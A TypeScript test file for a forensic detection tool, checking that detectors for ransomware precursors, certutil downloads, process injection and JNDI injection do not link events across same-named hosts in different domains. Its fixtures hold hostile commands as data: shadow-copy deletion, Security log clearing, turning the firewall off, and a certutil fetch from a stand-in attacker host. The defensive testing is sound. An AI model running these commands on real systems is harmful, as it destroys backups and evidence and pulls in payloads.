import { describe, it, expect } from "vitest";
import { findPrecursorGroups } from "../../src/analysis/ransomwarePrecursor.js";
import { transferLegs } from "../../src/analysis/certutilTransfer.js";
import { collectSatisfiedBy, type OpenCollectTarget } from "../../src/analysis/collectSatisfaction.js";
import {
  corroborateDownloadExecution,
  DOWNLOAD_EXECUTED_MARKER,
} from "../../src/analysis/downloadExecution.js";
import {
  corroborateInjectionSequences,
  INJECTION_SEQUENCE_MARKER,
} from "../../src/analysis/injectionSequence.js";
import { markJndiInjection } from "../../src/analysis/jndiInjection.js";
import {
  buildSecondLookRequests,
  resolveSecondLookRequests,
  type SecondLookRequest,
} from "../../src/analysis/secondLook.js";
import { PROVENANCE_NOTE } from "../../src/analysis/ntfsStreams.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";

// Detectors that pair rows on one host treat two different FQDNs as two machines (#3245). Shared
// fixture: two machines named ws01 in two domains, a bare ws01, and a ws02 control. A bare name
// still pairs with an FQDN of its short name when the case holds only one.
const EAST = "ws01.east.example.test";
const WEST = "ws01.west.example.test";
const WS02 = "ws02.west.example.test";

const T0 = Date.parse("2026-01-01T10:00:00Z");
const at = (sec: number) => new Date(T0 + sec * 1000).toISOString();
let seq = 0;
const ev = (over: Partial<ForensicEvent> = {}): ForensicEvent => ({
  id: `x${++seq}`,
  timestamp: at(0),
  description: "",
  severity: "Medium",
  mitreTechniques: [],
  relatedFindingIds: [],
  sourceScreenshots: [],
  ...over,
});
const byId = (events: readonly ForensicEvent[], id: string) => events.find((e) => e.id === id)!;

describe("ransomware precursors (#3245)", () => {
  const rows = (middle: string) => [
    ev({
      mitreTechniques: ["T1562.001"],
      asset: EAST,
      commandLine: "netsh advfirewall set allprofiles state off",
    }),
    ev({
      mitreTechniques: ["T1490"],
      asset: middle,
      timestamp: at(120),
      commandLine: "vssadmin delete shadows /all /quiet",
    }),
    ev({
      mitreTechniques: ["T1070.001"],
      asset: EAST,
      timestamp: at(240),
      commandLine: "wevtutil cl Security",
    }),
  ];
  it("does not build one window across ws01.east and ws01.west", () => {
    expect(findPrecursorGroups(rows(WEST))).toHaveLength(0);
    expect(findPrecursorGroups(rows(WS02))).toHaveLength(0);
  });
  it("joins a bare ws01 with the one FQDN of that name, labelled by the FQDN", () => {
    const g = findPrecursorGroups(rows("WS01"));
    expect(g).toHaveLength(1);
    expect(g[0].host).toBe(EAST);
  });
});

describe("certutil transfer legs (#3245)", () => {
  const legsWith = (fileHost: string) => {
    const c = ev({
      asset: EAST,
      processName: "certutil.exe",
      pid: 4321,
      description: "Process created: certutil.exe",
      commandLine: "certutil -urlcache -split -f http://evil.test/a.exe C:\\Users\\Public\\a.exe",
    });
    const write = ev({
      asset: fileHost,
      processName: "certutil.exe",
      pid: 4321,
      timestamp: at(1),
      action: "write",
      path: "C:\\Users\\Public\\a.exe",
    });
    return transferLegs(c, [c, write]);
  };
  it("does not take a file write on the other domain's ws01 as the leg", () => {
    expect(legsWith(WEST).fileWritten).toBe("");
    expect(legsWith(WS02).fileWritten).toBe("");
  });
  it("takes a bare-name write on the same short host", () => {
    expect(legsWith("WS01").fileWritten).toBe("C:\\Users\\Public\\a.exe");
  });
});

describe("collect satisfaction (#3245)", () => {
  const target: OpenCollectTarget = {
    key: `${EAST}|logs`,
    host: EAST,
    source: "logs",
    from: "nextStep",
    refId: "n1",
    summary: `collect logs from ${EAST}`,
    issuedAfterImportSeq: 0,
  };
  it("is not satisfied by a row from the other domain's ws01", () => {
    expect(collectSatisfiedBy(target, [ev({ id: "1e1", asset: WEST })])).toEqual([]);
  });
  it("is satisfied by the same FQDN in another spelling, or by the bare name", () => {
    expect(collectSatisfiedBy(target, [ev({ id: "1e1", asset: "WS01.East.Example.Test" })])).toEqual(["1e1"]);
    expect(collectSatisfiedBy(target, [ev({ id: "1e2", asset: "ws01" })])).toEqual(["1e2"]);
  });
  it("keeps the free-text tolerance: a port on the target host still matches its own machine", () => {
    const t = { ...target, host: `${EAST}:445` };
    expect(collectSatisfiedBy(t, [ev({ id: "1e1", asset: EAST })])).toEqual(["1e1"]);
    expect(collectSatisfiedBy(t, [ev({ id: "1e2", asset: WEST })])).toEqual([]);
  });
});

describe("download → execution (#3245)", () => {
  const mark = (asset: string) =>
    ev({
      id: "m1",
      description: `MFT: .\\Users\\x\\Downloads\\tool.exe — downloaded from the Internet zone (https://evil.example/tool.exe) — ${PROVENANCE_NOTE}`,
      path: "C:\\Users\\x\\Downloads\\tool.exe",
      sources: ["Sysmon"],
      asset,
    });
  const sysmon = (asset: string) =>
    ev({
      id: "s1",
      timestamp: at(3),
      description: "Sysmon 1 Process create: tool.exe",
      severity: "Low",
      path: "C:\\Users\\x\\Downloads\\tool.exe",
      sources: ["Sysmon"],
      canonical: { event: { category: "process", type: "start" } },
      asset,
    } as Partial<ForensicEvent>);
  it("does not corroborate a download on ws01.east with a run on ws01.west", () => {
    const out = corroborateDownloadExecution([mark(EAST), sysmon(WEST)]);
    expect(byId(out, "m1").description).not.toContain(DOWNLOAD_EXECUTED_MARKER);
  });
  it("corroborates a run on a bare ws01 when the case holds one ws01 FQDN", () => {
    const out = corroborateDownloadExecution([mark(EAST), sysmon("WS01")]);
    expect(byId(out, "m1").description).toContain(DOWNLOAD_EXECUTED_MARKER);
  });
});

describe("injection sequence (#3245)", () => {
  const ids = {
    subject: { kind: "process", id: "pid:100", name: "evil.exe", pid: 100 },
    object: { kind: "process", id: "pid:200", name: "notepad.exe", pid: 200 },
  };
  const access = (asset: string) =>
    ev({
      id: "a1",
      description: "Sysmon 10 ProcessAccess — opens notepad.exe with VM_WRITE|VM_OPERATION from evil.exe",
      asset,
      canonical: {
        event: { category: "process", type: "access", action: "access:vm_write,vm_operation" },
        ...ids,
      },
    } as Partial<ForensicEvent>);
  const thread = (asset: string) =>
    ev({
      id: "t1",
      timestamp: at(3),
      description: "Sysmon 8 CreateRemoteThread — creates a thread in notepad.exe from evil.exe",
      asset,
      canonical: {
        event: { category: "process", type: "remote_thread", action: "thread:unbacked:0x7ff600001000" },
        ...ids,
      },
    } as Partial<ForensicEvent>);
  it("does not pair a handle on ws01.east with a thread on ws01.west", () => {
    const out = corroborateInjectionSequences([access(EAST), thread(WEST)]);
    expect(byId(out, "t1").description).not.toContain(INJECTION_SEQUENCE_MARKER);
  });
  it("pairs the same machine's rows", () => {
    const out = corroborateInjectionSequences([access(EAST), thread(EAST)]);
    expect(byId(out, "t1").description).toContain(INJECTION_SEQUENCE_MARKER);
  });
});

describe("JNDI injection (#3245)", () => {
  const lookup = (asset: string) =>
    ev({
      description: "java outbound connection",
      processName: "java",
      pid: 100,
      action: "network_send",
      dstIp: "203.0.113.5",
      port: 1389,
      severity: "Low",
      asset,
    });
  const shell = (asset: string) =>
    ev({
      description: "Process create: bash",
      processName: "bash",
      parentName: "java",
      pid: 200,
      commandLine: "bash -c id",
      timestamp: at(1),
      severity: "Low",
      asset,
    });
  it("does not join a lookup on ws01.east with a shell on ws01.west", () => {
    const s = shell(WEST);
    expect(byId(markJndiInjection([lookup(EAST), s]), s.id).severity).toBe("Low");
  });
  it("joins a bare ws01 shell with the one ws01 FQDN", () => {
    const s = shell("ws01");
    expect(byId(markJndiInjection([lookup(EAST), s]), s.id).severity).toBe("High");
  });
});

describe("second-look host restriction (#3245)", () => {
  const req: SecondLookRequest = {
    source: "question",
    tag: "[second-look: q1]",
    label: "q1",
    keywords: ["exfil"],
    host: EAST,
    reason: "r",
  };
  const rows = [
    ev({ id: "a", description: "exfil", asset: EAST }),
    ev({ id: "b", description: "exfil", asset: WEST }),
    ev({ id: "c", description: "exfil", asset: "ws01" }),
  ];
  it("a restriction to ws01.east does not pull ws01.west rows", () => {
    const [res] = resolveSecondLookRequests([req], rows, new Set());
    expect(res.promotable.map((e) => e.id).sort()).toEqual(["a", "c"]);
  });
  it("a bare restriction still matches both machines", () => {
    const [res] = resolveSecondLookRequests([{ ...req, host: "WS01" }], rows, new Set());
    expect(res.promotable.map((e) => e.id).sort()).toEqual(["a", "b", "c"]);
  });
  it("a collect step's FQDN restriction is kept whole, not shortened", () => {
    const [r] = buildSecondLookRequests({
      keyQuestions: [
        {
          id: "q1",
          question: "exfil?",
          status: "unknown",
          answer: "",
          pointer: "",
          collect: { host: "WS01.East.Example.Test", logSource: "proxy logs" },
        },
      ],
    });
    expect(r.host).toBe(EAST);
  });
});
